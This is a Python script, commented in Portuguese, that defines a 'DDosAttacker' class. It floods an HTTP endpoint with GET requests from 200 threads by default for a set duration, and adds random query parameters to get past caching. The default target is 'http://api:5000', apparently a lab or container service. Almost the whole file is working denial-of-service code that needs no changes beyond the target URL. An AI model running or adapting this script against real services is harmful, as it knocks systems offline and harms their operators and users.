import os
import argparse
import requests
import threading
import time
import random
import logging
from queue import Queue

# Configuração agressiva
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)

class DDosAttacker:
    def __init__(self, target_url, num_threads=200, duration=120):
        self.target_url = target_url
        self.num_threads = num_threads
        self.duration = duration
        self.request_queue = Queue()
        self.session = requests.Session()
        adapter = requests.adapters.HTTPAdapter(
            pool_connections=100,
            pool_maxsize=100,
            max_retries=0
        )
        self.session.mount('http://', adapter)
        self.session.mount('https://', adapter)
        self.session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            "Accept-Language": "en-US,en;q=0.9",
            "Connection": "keep-alive"
        })

    def worker(self):
        while not self.request_queue.empty():
            try:
                url = self.request_queue.get()
                # Use new connection instead of session
                requests.get(url, timeout=2, 
                            headers={"Connection": "close"})
            except:
                pass
            finally:
                self.request_queue.task_done()

    def generate_urls(self):
        """Gera URLs com parâmetros aleatórios para evitar cache"""
        for _ in range(10000):  # 10k URLs únicas
            rand = random.randint(1, 10**6)
            yield f"{self.target_url}?rand={rand}&attack=true"

    def attack(self):
        logger.info(f"🔥 Iniciando ataque DDoS em {self.target_url}")
        logger.info(f"Threads: {self.num_threads} | Duração: {self.duration}s")
        
        # Preenche fila com URLs
        for url in self.generate_urls():
            self.request_queue.put(url)

        # Dispara threads
        threads = []
        for i in range(self.num_threads):
            t = threading.Thread(target=self.worker)
            t.daemon = True
            t.start()
            threads.append(t)

        # Mantém ataque pelo tempo definido
        time.sleep(self.duration)
        
        logger.info("✅ Ataque concluído")

if __name__ == "__main__":
    # Read parameters from environment variables or use defaults
    target_endpoint = os.getenv('TARGET_ENDPOINT', '/api/v1/data')
    duration = int(os.getenv('ATTACK_DURATION', '120'))
    threads = int(os.getenv('THREADS', '200'))
    
    # Parse command-line arguments (override environment variables)
    parser = argparse.ArgumentParser()
    parser.add_argument('--endpoint', default=target_endpoint)
    parser.add_argument('--duration', type=int, default=duration)
    parser.add_argument('--threads', type=int, default=threads)
    args = parser.parse_args()
    
    # Build full target URL
    target_url = f"http://api:5000{args.endpoint}"
    
    attacker = DDosAttacker(target_url, args.threads, args.duration)
    attacker.attack()